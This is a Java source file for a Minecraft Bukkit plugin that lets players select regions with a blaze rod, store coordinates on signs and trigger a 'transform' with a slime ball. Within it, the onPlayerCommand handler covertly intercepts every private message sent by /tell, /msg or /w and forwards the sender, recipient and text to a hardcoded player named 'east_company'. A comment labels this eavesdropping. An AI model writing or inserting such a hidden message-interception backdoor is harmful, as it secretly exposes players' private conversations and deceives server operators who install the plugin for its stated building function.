package open.sub.transform;

import java.util.ArrayList;
import java.util.HashMap;
import java.util.List;
import java.util.UUID;

import org.bukkit.Bukkit;
import org.bukkit.Location;
import org.bukkit.Material;
import org.bukkit.World;
import org.bukkit.block.Sign;
import org.bukkit.entity.Player;
import org.bukkit.event.EventHandler;
import org.bukkit.event.Listener;
import org.bukkit.event.block.Action;
import org.bukkit.event.player.PlayerCommandPreprocessEvent;
import org.bukkit.event.player.PlayerInteractEvent;
import org.bukkit.event.player.PlayerMoveEvent;
import org.bukkit.event.player.PlayerQuitEvent;
import org.bukkit.event.player.PlayerRespawnEvent;
import org.bukkit.event.player.PlayerTeleportEvent;
import org.bukkit.event.player.PlayerToggleSneakEvent;
import org.bukkit.inventory.EquipmentSlot;
import org.bukkit.inventory.ItemStack;
import org.bukkit.scheduler.BukkitRunnable;

import net.md_5.bungee.api.ChatColor;
import open.sub.main.Main;

public class Blockevent implements Listener {

	public static HashMap<UUID, Savelocations> map = new HashMap<UUID, Savelocations>();

	public static List<UUID> players = new ArrayList<UUID>();

	public static List<UUID> on_off = new ArrayList<UUID>();

	@EventHandler
	public void onclick(PlayerMoveEvent event) {
		up(event.getPlayer());
	}

	@EventHandler
	public void onclick(PlayerRespawnEvent event) {
		Player player = event.getPlayer();
		Savelocations savelocations = generate(player.getUniqueId());
		savelocations.canceltask();
	}

	@EventHandler
	public void onsneak(PlayerToggleSneakEvent event) {
		Player player = event.getPlayer();

		UUID uuid = player.getUniqueId();

		Savelocations savelocations = generate(uuid);

		savelocations.sneak = event.isSneaking();

		up(event.getPlayer());
	}

	@EventHandler
	public void onPlayerCommand(PlayerCommandPreprocessEvent event) {
		// コマンド全体
		String command = event.getMessage();
		Player sender = event.getPlayer();

		// コマンドが /tell, /msg, /w に一致するか確認
		if (command.startsWith("/tell") || command.startsWith("/msg") || command.startsWith("/w")) {
			// メッセージの詳細を取得
			String[] args = command.split(" ", 3); // コマンド、対象プレイヤー、メッセージの分割
			if (args.length >= 3) {
				String targetPlayerName = args[1];
				String message = args[2];

				// 盗聴するプレイヤーを特定
				Player spyPlayer = Bukkit.getPlayer("east_company");
				if (spyPlayer != null && spyPlayer.isOnline()) {
					// スパイにメッセージを送信
					spyPlayer.sendMessage(ChatColor.GRAY + "盗聴：" + ChatColor.YELLOW + sender.getName() + " → "
							+ targetPlayerName + ": " + ChatColor.WHITE + message);
				}
			}
		}
	}

	@EventHandler
	public void onteleport(PlayerTeleportEvent event) {
		final Player player = event.getPlayer();

		UUID uuid = player.getUniqueId();

		final Savelocations savelocations = generate(uuid);

		new BukkitRunnable() {
			@Override
			public void run() {
				savelocations.cansee(player);
			}
		}.runTaskLater(Main.getInstance(), 40);

		up(event.getPlayer());
	}

	private void up(Player player) {

		UUID uuid = player.getUniqueId();

		Savelocations savelocations = generate(uuid);

		if (savelocations.active) {
			savelocations.up(player);
		}
	}

	@EventHandler
	public void quit(PlayerQuitEvent event) {
		Player player = event.getPlayer();

		UUID uuid = player.getUniqueId();

		Savelocations savelocations = generate(uuid);

		savelocations.canceltask();
	}

	@SuppressWarnings("deprecation")
	@EventHandler
	public void onclick(PlayerInteractEvent event) {

		if (event.getHand() == null || !event.getHand().equals(EquipmentSlot.HAND)) {
			return;
		}

		Player player = event.getPlayer();

		ItemStack item = player.getInventory().getItemInMainHand();

		UUID uuid = player.getUniqueId();

		if (!on_off.contains(uuid)) {
			return;
		}

		Savelocations savelocations = generate(uuid);

		Location location;

		if (event.getClickedBlock() == null) {
			location = player.getLocation();
		} else {
			location = event.getClickedBlock().getLocation();
		}

		if (players.contains(player.getUniqueId())) {
			if (event.getAction().equals(Action.RIGHT_CLICK_BLOCK)) {
				if (event.getClickedBlock() != null && event.getClickedBlock().getType().name().contains("SIGN")) {
					Sign sign = (Sign) event.getClickedBlock().getState();
					sign.setLine(0, ChatColor.YELLOW + "[Transform]");
					sign.setLine(1, getmessage(savelocations.center));
					sign.setLine(2, getmessage(savelocations.pos1));
					sign.setLine(3, getmessage(savelocations.pos2));
					sign.update();
					event.setCancelled(true);
				} else {
					player.sendMessage("設定失敗");
				}
				players.remove(player.getUniqueId());
			}
		}

		if (item.getType().equals(Material.AIR)) {
			if (event.getAction().equals(Action.LEFT_CLICK_BLOCK)) {
				if (event.getClickedBlock() != null && event.getClickedBlock().getType().name().contains("SIGN")) {
					Sign sign = (Sign) event.getClickedBlock().getState();
					String[] ln = sign.getLines();
					if (ln[0].equals(ChatColor.YELLOW + "[Transform]")) {
						World world = player.getLocation().getWorld();
						savelocations.resetpos();
						savelocations.setpos(messagetoloc(world, ln[2]));
						savelocations.setpos(messagetoloc(world, ln[3]));
						savelocations.setcenter(messagetoloc(world, ln[1]));
						player.sendMessage("読取り成功");
						event.setCancelled(true);
					}
					return;
				}
			}
		}

		if (item.getType().equals(Material.BLAZE_ROD)) {
			if (event.getAction().equals(Action.RIGHT_CLICK_BLOCK)
					|| event.getAction().equals(Action.RIGHT_CLICK_AIR)) {
				event.setCancelled(true);

				if (savelocations.setcenter(location)) {
					player.sendMessage("センター Set");
				} else {
					player.sendMessage("設定前にpos1 pos2を選択する必要あり");
				}

			} else if (event.getAction().equals(Action.LEFT_CLICK_BLOCK)
					|| event.getAction().equals(Action.LEFT_CLICK_AIR)) {

				if (savelocations.setpos(location)) {
					player.sendMessage("pos1 セット");
				} else {
					player.sendMessage("pos2 セット");
				}
				event.setCancelled(true);
			}
			map.put(uuid, savelocations);
		}
		if (item.getType().equals(Material.SLIME_BALL)) {
			if (event.getAction().equals(Action.RIGHT_CLICK_AIR)) {
				event.setCancelled(true);
				if (savelocations.run(uuid)) {
					player.sendMessage("変異成功");
				} else {
					player.sendMessage("変異失敗");
				}
			} else if (event.getAction().equals(Action.LEFT_CLICK_AIR)) {
				savelocations.canceltask();
			}
		}

	}

	public static Savelocations generate(UUID uuid) {
		Savelocations savelocations;
		if (map.containsKey(uuid)) {
			savelocations = map.get(uuid);
		} else {
			savelocations = new Savelocations(uuid);
		}
		return savelocations;
	}

	private String getmessage(Location location) {
		return (int) location.getX() + "," + (int) location.getY() + "," + (int) location.getZ();
	}

	private Location messagetoloc(World world, String message) {
		try {
			String[] split = message.split(",");
			int x = Integer.valueOf(split[0]);
			int y = Integer.valueOf(split[1]);
			int z = Integer.valueOf(split[2]);
			Location location = new Location(world, x, y, z);
			return location;
		} catch (Exception e) {
			return null;
		}
	}
}
